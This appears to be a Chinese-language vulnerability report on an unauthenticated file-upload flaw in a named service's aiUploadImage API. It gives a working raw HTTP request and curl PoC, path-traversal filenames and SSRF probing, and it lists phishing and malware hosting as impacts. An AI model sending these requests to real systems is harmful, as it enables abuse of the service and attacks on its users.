# EaglePOP /api/web/hall/aiUploadImage 未授权任意类型文件上传（写入公共 S3 品牌域）

## 前置条件

- 目标品牌域名 443 可达（Cloudflare 前置；直连即可，无需代理）
- 无需任何账号 / token / Cookie / 签名
- 接口频控约 1 次/分钟

## 1) 无鉴权上传（主判据）

```
POST /api/web/hall/aiUploadImage HTTP/2
Host: eaglepop.us
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="artex-poc.html"
Content-Type: text/html

<!doctype html><html><body><h1>ARTEX-SSRF-PROBE</h1></body></html>
------X--
```

等价 curl：

```bash
curl -sS -X POST https://eaglepop.us/api/web/hall/aiUploadImage \
  -F 'file=@probe.html;filename=artex-poc.html;type=text/html'
```

响应：

```
HTTP/2 200
{"code":0,"data":{"url":"https://s3uscmpl.eaglepop.us/client/aiUploadImage/20261111094744gtzys7.html"},"message":"success"}
```

判定：`code=0` 且 data.url 指向 `https://s3uscmpl.<brand>/client/aiUploadImage/...` 即命中未授权 + 无类型校验。

## 2) 匿名回读

```
GET https://s3uscmpl.eaglepop.us/client/aiUploadImage/20261111094744gtzys7.html HTTP/2
```

响应：

```
HTTP/2 200
content-type: application/octet-stream
content-length: 103
x-amz-server-side-encryption: AES256
server: cloudflare

<!doctype html><html><body><h1>ARTEX-SSRF-PROBE</h1><script>document.title="pwn"</script></body></html>
```

证明上传物落在生产桶 us-cmpl-s3（CNAME s3uscmpl.eaglepop.us）且公网匿名可读。

## 3) 阴性对照：同批接口要登录

```
POST /api/web/hall/uploadImage HTTP/2
Host: eaglepop.us
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="t.png"
Content-Type: image/png

<PNG bytes>
------X--
```

响应：

```
HTTP/2 200
{"code":401,"message":"Not logged in, please log in first"}
```

→ 反证 aiUploadImage 是漏鉴权的异常接口，而不是站点整体无鉴权。

## 4) 类型与路径可控性

- `.svg`（image/svg+xml，含外部实体）→ code=0
- `.html`（text/html）→ code=0
- 均未做扩展名/MIME 校验
- `filename="../../evil.html"`、`filename="a/b.html"` → 均落回 `client/aiUploadImage/<ts><rand>.html`，路径穿越被中和，不能覆盖桶内其它前缀（如 channelPackage APK 热更包）

## 5) 阴性结论：不是 SSRF

imageUrl / url / imgUrl 等 24 个候选参数名投 webhook.site 回调 → 全部 500 且 0 回调；SVG 外部实体/外链上传后无回连。该接口只消费 multipart 的 file 部件，不做服务端抓取。

## 影响

- 借品牌子域 s3uscmpl.<brand> 匿名托管任意内容：钓鱼页、APK、恶意载荷分发、存储滥用
- 上传物可被该桶匿名 ListBucket 枚举（见桶枚举相关条目）
- 因 key 不可控、无脚本解析，不构成 RCE / 供应链投毒；定级 medium
